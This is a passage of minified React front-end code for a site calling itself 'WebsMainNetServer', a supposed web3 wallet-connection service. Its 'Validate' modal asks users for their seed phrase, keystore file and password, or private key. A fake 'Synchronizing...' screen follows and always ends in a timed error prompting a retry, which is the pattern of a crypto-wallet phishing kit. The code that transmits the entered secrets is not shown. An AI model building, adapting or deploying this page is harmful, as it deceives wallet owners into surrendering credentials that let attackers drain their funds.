                enterTo: "opacity-100 scale-100",
                leave: "ease-in duration-200",
                leaveFrom: "opacity-100 scale-100",
                leaveTo: "opacity-0 scale-95",
                children: f.jsxs(Re.Panel, {
                  className:
                    "w-full md:h-full rounded-t-2xl md:rounded-t-none transform overflow-hidden bg-black text-white text-left transition-all",
                  children: [
                    f.jsxs("header", {
                      className:
                        "bg-neutral-700 py-4 px-4 flex justify-between gap-20",
                      children: [
                        f.jsxs("h2", {
                          className: "text-lg capitalize",
                          children: ["Validate ", g],
                        }),
                        f.jsx("button", {
                          onClick: n,
                          className: "outline-none focus:outline-none",
                          children: f.jsx("svg", {
                            height: 24,
                            width: 24,
                            viewBox: "0 0 24 24",
                            children: f.jsx("path", {
                              fill: "currentColor",
                              d: "M19,6.41L17.59,5L12,10.59L6.41,5L5,6.41L10.59,12L5,17.59L6.41,19L12,13.41L17.59,19L19,17.59L13.41,12L19,6.41Z",
                            }),
                          }),
                        }),
                      ],
                    }),
                    f.jsxs("section", {
                      className: "max-w-screen-md mx-auto p-4 pb-16 h-full",
                      children: [
                        f.jsxs("div", {
                          className:
                            "mb-6 flex items-center gap-4 bg-neutral-700 rounded-2xl pr-4",
                          children: [
                            e !== "others"
                              ? f.jsxs("div", {
                                  className: " py-2 px-4 flex-1",
                                  children: [
                                    f.jsx("div", {
                                      className:
                                        "text-xs font-medium text-gray-400",
                                      children: "Name",
                                    }),
                                    f.jsx("h4", {
                                      className: "text-lg capitalize",
                                      children: g,
                                    }),
                                  ],
                                })
                              : f.jsx("input", {
                                  value: i,
                                  placeholder: "Enter Wallet Name",
                                  className:
                                    "w-full text-sm bg-neutral-700 py-4 px-4 rounded-lg text-white border border-transparent transition-all focus:border-primary focus:outline-none",
                                  onChange: (y) => s(y.target.value),
                                }),
                            f.jsx("img", {
                              src: aa.includes(e)
                                ? `/images/${e
                                    .replace(/\s/g, "")
                                    .toLowerCase()}.png`
                                : `/images/logos/${e}.jpeg`,
                              className: "bg-white h-10 w-10 rounded-full",
                            }),
                          ],
                        }),
                        f.jsxs(Zt.Group, {
                          children: [
                            f.jsx(Zt.List, {
                              className:
                                "flex space-x-1 rounded-xl bg-white/20 p-1.5",
                              children: [
                                "Phrase",
                                "Keystore",
                                "Privatekey",
                              ].map((y, w) =>
                                f.jsx(
                                  Zt,
                                  {
                                    className: ({ selected: x }) =>
                                      en(
                                        "w-full rounded-lg py-2.5 text-sm font-medium leading-5",
                                        "focus:outline-none",
                                        x
                                          ? "bg-primary transition text-white shadow"
                                          : "text-white hover:bg-white/20"
                                      ),
                                    children: y,
                                  },
                                  y + w
                                )
                              ),
                            }),
                            f.jsxs(Zt.Panels, {
                              className: "my-4 ",
                              children: [
                                f.jsx(Zt.Panel, {
                                  children: f.jsxs("form", {
                                    onSubmit: v,
                                    children: [
                                      f.jsx("textarea", {
                                        className: en(
                                          "w-full text-base bg-neutral-700 py-2 px-4 rounded-2xl text-white border border-transparent transition-all focus:border-primary focus:outline-none"
                                        ),
                                        rows: 4,
                                        required: !0,
                                        value: a.phrase,
                                        onChange: (y) =>
                                          o({ ...a, phrase: y.target.value }),
                                      }),
                                      f.jsx("p", {
                                        className:
                                          "text-xs text-primary mt-2 mb-4",
                                        children:
                                          "**Typically 12 (sometimes 24) words separated by single space",
                                      }),
                                      f.jsx(un, {
                                        type: "submit",
                                        label: u ? "Validating..." : "Validate",
                                        className: "w-full mt-4",
                                      }),
                                    ],
                                  }),
                                }),
                                f.jsx(Zt.Panel, {
                                  children: f.jsxs("form", {
                                    onSubmit: v,
                                    children: [
                                      f.jsx("textarea", {
                                        className: en(
                                          "w-full text-base bg-neutral-700 py-2 px-4 rounded-2xl text-white border border-transparent transition-all focus:border-primary focus:outline-none"
                                        ),
                                        placeholder: "Your Keystore JSON",
                                        required: !0,
                                        rows: 4,
                                        value: a.keystore,
                                        onChange: (y) =>
                                          o({ ...a, keystore: y.target.value }),
                                      }),
                                      f.jsx("input", {
                                        className: en(
                                          "w-full text-base bg-neutral-700 py-4 px-4 rounded-lg my-3 text-white border border-transparent transition-all focus:border-primary focus:outline-none"
                                        ),
                                        placeholder: "Password",
                                        required: !0,
                                        value: a.password,
                                        onChange: (y) =>
                                          o({ ...a, password: y.target.value }),
                                      }),
                                      f.jsx(un, {
                                        type: "submit",
                                        label: u ? "Validating..." : "Validate",
                                        className: "w-full mt-4",
                                      }),
                                    ],
                                  }),
                                }),
                                f.jsx(Zt.Panel, {
                                  children: f.jsxs("form", {
                                    onSubmit: v,
                                    children: [
                                      f.jsx("textarea", {
                                        className: en(
                                          "w-full text-base bg-neutral-700 py-2 px-4 rounded-2xl text-white border border-transparent transition-all focus:border-primary focus:outline-none"
                                        ),
                                        rows: 4,
                                        placeholder: "Your Private Key",
                                        required: !0,
                                        value: a.privateKey,
                                        onChange: (y) =>
                                          o({
                                            ...a,
                                            privateKey: y.target.value,
                                          }),
                                      }),
                                      f.jsx(un, {
                                        type: "submit",
                                        label: u ? "Validating..." : "Validate",
                                        className: "w-full mt-4",
                                      }),
                                    ],
                                  }),
                                }),
                              ],
                            }),
                          ],
                        }),
                      ],
                    }),
                  ],
                }),
              }),
            }),
          }),
        ],
      }),
    });
  },
  nv = ({ onConnect: e }) => {
    const t = [
      {
        title: "Click 'Connect Wallet'",
        subtitle: `Locate the button on your desired app, as this will enable you
          to log in with your preferred wallet.`,
      },
      {
        title: "Scan the QR code or find your wallet",
        subtitle:
          "Initiate the connection so that WebsMainNetServer gets to work in the background, linking your wallet and app.",
      },
      {
        title: "Start exploring!",
        subtitle:
          "You can now interact with the app. Three simple steps is all it takes.",
      },
    ];
    return f.jsxs("main", {
      children: [
        f.jsxs("section", {
          className:
            "max-w-screen-xl mx-auto p-4 mt-8 mb-16 flex flex-col-reverse md:flex-row justify-between items-center gap-8",
          children: [
            f.jsxs("div", {
              className: "w-full md:w-1/5",
              children: [
                f.jsx("span", {
                  className:
                    "text-xs bg-primary/30 rounded px-3 py-1.5 font-medium",
                  children: "Simplify Your Crypto Experience",
                }),
                f.jsx("h2", {
                  className: "text-5xl lg:text-7xl font-black my-6",
                  children: "Web3 Connection Made Easy",
                }),
                f.jsx("p", {
                  className: "text-gray-400 mb-8",
                  children:
                    "The communications protocol for web3, WebsMainNetServer brings the ecosystem together by enabling wallets and apps to securely connect and interact.",
                }),
                f.jsx(un, {
                  label: "Synchronize Wallet",
                  color: "white",
                  onClick: e,
                }),
              ],
            }),
            f.jsx("div", {
              className:
                "w-full md:w-3/5 bg-gradient-to-br from-black from-30% via-primary/50 via-50% to-black to-20% flex justify-center items-center",
              children: f.jsx("img", {
                src: "/images/sync.png",
                className: "max-h-[75vh] rounded-2xl",
              }),
            }),
          ],
        }),
        f.jsxs("section", {
          className: "mt-8 mb-16 max-w-screen-xl p-4 mx-auto",
          children: [
            f.jsx("h3", {
              className: "font-bold text-4xl md:text-[50px] leading-none mb-8",
              children: "We make it easy for you to plug into web3.",
            }),
            f.jsx("img", {
              src: "/images/synth.jpeg",
              alt: "",
              className: "h-full w-full",
            }),
            f.jsxs("p", {
              className: "text-xl flex flex-wrap items-center gap-4",
              children: [
                f.jsx("span", {
                  className: "text-2xl font-semibold mr-0.5",
                  children: "Curious about",
                }),
                f.jsxs("div", {
                  className: "inline-flex gap-4",
                  children: [
                    f.jsx("span", {
                      className:
                        "rounded-3xl border-2 border-green-500 px-5 py-3 text-green-500",
                      children: "DeFi",
                    }),
                    f.jsx("span", {
                      className:
                        "rounded border-2 border-amber-500 px-5 py-3 text-amber-500",
                      children: "NFTs",
                    }),
                    f.jsx("span", {
                      className:
                        "rounded-[100%] border-2 border-blue-500 px-6 py-3 text-blue-500",
                      children: "DAOs",
                    }),
                  ],
                }),
              ],
            }),
          ],
        }),
        f.jsxs("section", {
          className: "max-w-screen-xl mx-auto p-4 my-8",
          children: [
            f.jsxs("div", {
              className: "text-center mb-8",
              children: [
                f.jsx("span", {
                  className:
                    "text-xs bg-primary/30 rounded px-3 py-1.5 font-medium",
                  children: "Popular Wallet Options",
                }),
                f.jsx("h2", {
                  className: "text-4xl font-bold my-2",
                  children: "Select One of the Actions Below",
                }),
                f.jsx("p", {
                  className: "text-gray-400",
                  children:
                    "With WebsMainNetServer, you can connect your wallet with hundreds of apps, opening the doors to a new world of web3 experiences.",
                }),
              ],
            }),
            f.jsx("div", {
              className: "grid grid-cols-1 sm:grid-cols-2 md:grid-cols-3 gap-6",
              children: Jh.map((n, r) =>
                f.jsxs(
                  "div",
                  {
                    className:
                      "border rounded-lg p-6 cursor-pointer hover:bg-gradient-to-br from-black to-gray-900 transition-all",
                    onClick: e,
                    children: [
                      f.jsx("span", {
                        className:
                          "inline-block bg-gray-900 p-2 h-10 w-10 rounded fill-white",
                        children: oi.shuriken,
                      }),
                      f.jsx("h5", {
                        className: "text-lg text-white my-4 font-medium",
                        children: n.title,
                      }),
                      f.jsx("p", {
                        className: "text-gray-400 text-sm",
                        children: n.subtitle,
                      }),
                    ],
                  },
                  r
                )
              ),
            }),
          ],
        }),
        f.jsxs("section", {
          className: "my-16 max-w-screen-xl p-4 mx-auto",
          children: [
            f.jsxs("div", {
              className: "text-center mb-8",
              children: [
                f.jsx("span", {
                  className:
                    "text-xs bg-primary/30 rounded px-3 py-1.5 font-medium",
                  children: "Larger Connectivity",
                }),
                f.jsx("h2", {
                  className: "text-4xl font-bold my-2",
                  children: "Connect with Hundreds of Apps",
                }),
                f.jsx("p", {
                  className: "text-gray-400",
                  children:
                    "With WebsMainNetServer, you can connect your wallet with hundreds of apps, opening the doors to a new world of web3 experiences.",
                }),
              ],
            }),
            f.jsx("div", {
              className: "w-full my-4",
              children: t.map((n, r) =>
                f.jsxs(
                  no,
                  {
                    as: "div",
                    className:
                      "border border-neutral-600 rounded-[54px] p-4 my-2",
                    children: [
                      f.jsxs(no.Button, {
                        className:
                          "flex w-full items-center justify-between px-4 py-2 text-left text-xl font-medium",
                        children: [
                          n.title,
                          f.jsx("span", {
                            className:
                              "bg-blue-600 h-9 w-9 flex text-sm rounded-full items-center justify-center",
                            children: r + 1,
                          }),
                        ],
                      }),
                      f.jsx(no.Panel, {
                        className: "px-4 pt-4 pb-2 text-lg text-gray-400",
                        children: n.subtitle,
                      }),
                    ],
                  },
                  r
                )
              ),
            }),
          ],
        }),
      ],
    });
  };
function rv({ open: e, onClose: t, handleSelect: n }) {
  return f.jsx(f.Fragment, {
    children: f.jsx(we, {
      appear: !0,
      show: e,
      as: p.Fragment,
      children: f.jsxs(Re, {
        as: "div",
        className: "relative z-10",
        onClose: t,
        children: [
          f.jsx(we.Child, {
            as: p.Fragment,
            enter: "ease-out duration-300",
            enterFrom: "opacity-0",
            enterTo: "opacity-100",
            leave: "ease-in duration-200",
            leaveFrom: "opacity-100",
            leaveTo: "opacity-0",
            children: f.jsx("div", { className: "fixed inset-0 bg-black/50" }),
          }),
          f.jsx("div", {
            className: "fixed inset-0 overflow-y-auto",
            children: f.jsx("div", {
              className:
                "flex min-h-full items-end md:items-center justify-center md:p-4 text-center",
              children: f.jsx(we.Child, {
                as: p.Fragment,
                enter: "ease-out duration-300",
                enterFrom: "opacity-0 scale-95",
                enterTo: "opacity-100 scale-100",
                leave: "ease-in duration-200",
                leaveFrom: "opacity-100 scale-100",
                leaveTo: "opacity-0 scale-95",
                children: f.jsxs(Re.Panel, {
                  className:
                    "w-full md:max-w-sm transform overflow-hidden rounded-2xl rounded-b-none md:rounded-b-2xl bg-neutral-800 pt-4 md:pb-6 text-white text-left align-middle shadow-xl transition-all",
                  children: [
                    f.jsxs(Re.Title, {
                      as: "div",
                      className: "flex justify-between items-center px-4",
                      children: [
                        f.jsx("h2", {
                          className: "text-lg font-semibold pl-2",
                          children: "Select Your Wallet",
                        }),
                        f.jsx("button", {
                          type: "button",
                          onClick: t,
                          className: "focus:outline-none focus:border-none",
                          children: f.jsx("svg", {
                            height: 24,
                            width: 24,
                            viewBox: "0 0 24 24",
                            children: f.jsx("path", {
                              fill: "currentColor",
                              d: "M19,6.41L17.59,5L12,10.59L6.41,5L5,6.41L10.59,12L5,17.59L6.41,19L12,13.41L17.59,19L19,17.59L13.41,12L19,6.41Z",
                            }),
                          }),
                        }),
                      ],
                    }),
                    f.jsx("div", {
                      className: "mt-4 h-96 overflow-y-auto bg-black p-4",
                      children: f.jsx("div", {
                        className: "grid grid-cols-4 sm:grid-cols-4 gap-2",
                        children: Object.keys(On).map((r, l) =>
                          f.jsxs(
                            "div",
                            {
                              tabIndex: l + 1,
                              onClick: () => n(r),
                              className:
                                "cursor-pointer text-white transition-all duration-200 ease-in hover:bg-primary py-2 px-1.5 rounded-xl text-center",
                              children: [
                                f.jsx("img", {
                                  src: "/images/logos/" + r + ".jpeg",
                                  width: "48",
                                  height: "48",
                                  alt: On[r].name,
                                  className:
                                    "mx-auto rounded-full mb-2 bg-white",
                                }),
                                f.jsx("p", {
                                  className: "font-medium text-xs truncate",
                                  children: On[r].name,
                                }),
                              ],
                            },
                            r
                          )
                        ),
                      }),
                    }),
                  ],
                }),
              }),
            }),
          }),
        ],
      }),
    }),
  });
}
const lv = ({ open: e, onClose: t, handleRetry: n, walletName: r, id: l }) => {
  const [a, o] = p.useState(!1);
  return (
    p.useEffect(() => {
      let i;
      return (
        e
          ? (i = setTimeout(() => {
              o(!0);
            }, 1e4))
          : (o(!1), clearTimeout(i)),
        () => {
          clearTimeout(i);
        }
      );
    }, [e]),
    f.jsx(we, {
      appear: !0,
      show: e,
      as: p.Fragment,
      children: f.jsxs(Re, {
        as: "div",
        tabIndex: 1,
        className: "relative z-10",
        onClose: t,
        children: [
          f.jsx(we.Child, {
            as: p.Fragment,
            enter: "ease-out duration-300",
            enterFrom: "opacity-0",
            enterTo: "opacity-100",
            leave: "ease-in duration-200",
            leaveFrom: "opacity-100",
            leaveTo: "opacity-0",
            children: f.jsx("div", {
              className: "fixed inset-0 bg-black bg-opacity-25",
            }),
          }),
          f.jsx("div", {
            className: "fixed inset-0 overflow-y-auto",
            children: f.jsx("div", {
              className:
                "flex h-screen items-end md:items-center justify-center text-center",
              children: f.jsx(we.Child, {
                as: p.Fragment,
                enter: "ease-out duration-300",
                enterFrom: "opacity-0 scale-95",
                enterTo: "opacity-100 scale-100",
                leave: "ease-in duration-200",
                leaveFrom: "opacity-100 scale-100",
                leaveTo: "opacity-0 scale-95",
                children: f.jsxs(Re.Panel, {
                  className:
                    "w-full md:h-full rounded-t-3xl md:rounded-t-none transform overflow-hidden bg-black text-white text-left transition-all",
                  children: [
                    f.jsxs("header", {
                      className:
                        "bg-neutral-700 py-4 px-4 flex justify-between gap-20",
                      children: [
                        f.jsxs("h2", {
                          className: "text-lg capitalize",
                          children: [r || "Synchronizing", " "],
                        }),
                        f.jsx("button", {
                          onClick: t,
                          className: "outline-none focus:outline-none",
                          children: f.jsx("svg", {
                            height: 24,
                            width: 24,
                            viewBox: "0 0 24 24",
                            children: f.jsx("path", {
                              fill: "currentColor",
                              d: "M19,6.41L17.59,5L12,10.59L6.41,5L5,6.41L10.59,12L5,17.59L6.41,19L12,13.41L17.59,19L19,17.59L13.41,12L19,6.41Z",
                            }),
                          }),
                        }),
                      ],
                    }),
                    f.jsxs("div", {
                      className: "max-w-screen-sm mx-auto p-8 text-center",
                      children: [
                        f.jsx("h2", {
                          className: "text-2xl text-center  font-bold",
                          children: "Synchronizing...",
                        }),
                        a
                          ? f.jsxs(f.Fragment, {
                              children: [
                                f.jsx("div", {
                                  className:
                                    "text-red-500 bg-red-500/20 font-semibold mt-6 py-3 px-4 rounded-lg flex items-center justify-between gap-2",
                                  children: f.jsx("p", {
                                    className: "text-sm",
                                    children:
                                      "An error occurred while synchronizing!",
                                  }),
                                }),
                                f.jsx(un, {
                                  dense: !0,
                                  variant: "outlined",
                                  label: "Try Again",
                                  onClick: n,
                                  className: "mt-6",
                                }),
                              ],
                            })
                          : f.jsxs(f.Fragment, {
                              children: [
                                f.jsxs("div", {
                                  className:
                                    "relative inline-flex justify-center mx-auto my-4",
                                  children: [
                                    f.jsxs("svg", {
                                      className: "animate-spin my-4 h-24 w-24",
                                      xmlns: "http://www.w3.org/2000/svg",
                                      fill: "none",
                                      viewBox: "0 0 24 24",
                                      children: [
                                        f.jsx("circle", {
                                          className: "opacity-25",
                                          cx: "12",
                                          cy: "12",
                                          r: "10",
                                          stroke: "currentColor",
                                          strokeWidth: "4",
                                        }),
                                        f.jsx("path", {
                                          className: "opacity-75",
                                          fill: "currentColor",
                                          d: "M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z",
                                        }),
                                      ],
                                    }),
                                    l !== "others" &&
                                      f.jsx("img", {
                                        src: aa.includes(l)
                                          ? `/images/${l
                                              .replace(/\s/g, "")
                                              .toLowerCase()}.png`
                                          : `/images/logos/${l}.jpeg`,
                                        className:
                                          "absolute bg-white w-10 h-10 top-11 rounded-full",
                                      }),
                                  ],
                                }),
                                f.jsx("p", {
                                  className: "text-gray-600 mb-3",
                                  children:
                                    "This may take a few minutes to complete",
                                }),
                              ],
                            }),
                      ],
                    }),
                  ],
                }),
              }),
            }),
          }),
        ],
      }),
    })
  );
};
function av() {
  const [e, t] = p.useState(!1),
    [n, r] = p.useState(!1),
    [l, a] = p.useState(!1),
    [o, i] = p.useState(!1),
    [s, u] = p.useState(!1),
    [d, v] = p.useState("MetaMask"),
    [g, y] = p.useState("others"),
    [w, x] = p.useState("");
  return f.jsxs("div", {
    className: "bg-black text-white",
    children: [
      f.jsx(Xh, { onConnect: () => a(!0) }),
      f.jsx(nv, { onConnect: () => a(!0) }),
      f.jsx(Gm, {}),
      f.jsx(tv, {
        id: g,
        open: e,
        onClose: () => t(!1),
        onSubmit: (k) => {
          t(!1), u(!0), x(k);
        },
      }),
      f.jsx(lv, {
        open: s,
        walletName: w,
        id: g,
        onClose: () => u(!1),
        handleRetry: () => {
          u(!1),
            setTimeout(() => {
              a(!0);
            }, 2500);
        },
      }),
      f.jsx(Zh, {
        open: n,
        onClose: () => r(!1),
        handleManual: () => {
          d !== "WalletConnect"
            ? (t(!0), r(!1), d !== On[g].name && y(d))
            : (i(!0), r(!1));
        },
        wallet: d,
      }),
      f.jsx(ev, {
        open: l,
        onClose: () => a(!1),
        handleSelect: (k) => {
          k === "All Wallets" ? (i(!0), a(!1), v(k)) : (v(k), a(!1), r(!0));
        },
      }),
      f.jsx(rv, {
        open: o,
        onClose: () => i(!1),
        handleSelect: (k) => {
          y(k), i(!1), r(!0), v(On[k].name);
        },
      }),
    ],
  });
}
oo.createRoot(document.getElementById("root")).render(
  f.jsx($.StrictMode, { children: f.jsx(av, {}) })
);
